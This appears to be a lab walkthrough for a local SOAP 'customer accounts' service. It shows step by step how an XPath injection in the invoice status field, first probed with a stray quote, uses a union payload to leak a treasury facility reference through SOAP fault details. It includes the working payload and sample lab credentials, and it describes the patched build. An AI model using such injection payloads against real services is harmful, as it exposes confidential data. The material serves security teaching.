# SOAP-05 · Customer accounts service: data in SOAP fault details

**Goal:** read the per-reset reference of the Northgate Commercial Bank facility.
**Engine:** JDK 21.0.13 JAXP, XPath 1.0. **API:** SOAP 1.1, `http://127.0.0.1:8780/soap/CustomerAccounts` (WSDL: `?wsdl`).

1. Get an API token, then read the WSDL (`curl -s 'http://127.0.0.1:8780/soap/CustomerAccounts?wsdl'`):

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

2. Ask for the total of Fennwick Bakeries' paid invoices:

   ```http
   POST /soap/CustomerAccounts HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer TOKEN
   Content-Type: text/xml; charset=utf-8
   SOAPAction: "urn:nexacorp:accounts:2022#GetInvoiceTotal"

   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body>
     <acc:GetInvoiceTotal xmlns:acc="urn:nexacorp:accounts:2022">
       <acc:customerId>C-20402</acc:customerId>
       <acc:status>paid</acc:status>
     </acc:GetInvoiceTotal>
   </soap:Body></soap:Envelope>
   ```

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Content-Type: text/xml; charset=utf-8' -H 'SOAPAction: "urn:nexacorp:accounts:2022#GetInvoiceTotal"' --data-binary @total.xml http://127.0.0.1:8780/soap/CustomerAccounts
   ```

   The answer is 6475.03 over 3 invoices.
3. Send `<acc:status>paid'</acc:status>`. The Server fault "Invoice total could not be calculated." carries a
   `QueryFault` detail with the JAXP message `misquoted literal... expected single quote!`: the status is inside a
   quoted literal of the query `…/invoice[@status='{status}']/@amount`.
4. The amounts are parsed one by one. Add a node that is not a number with a union:

   ```xml
   <acc:status>x']/@amount | /crm/finance/treasury/facility/@reference | /x[@y='</acc:status>
   ```

   The fault detail is now an `AmountConversionFault` whose `<acc:value>` is `TRF-…`, the facility reference.
   The lab is solved.
5. The patched build accepts only paid, open or overdue, binds `$id` and `$status`, and its faults carry no detail.
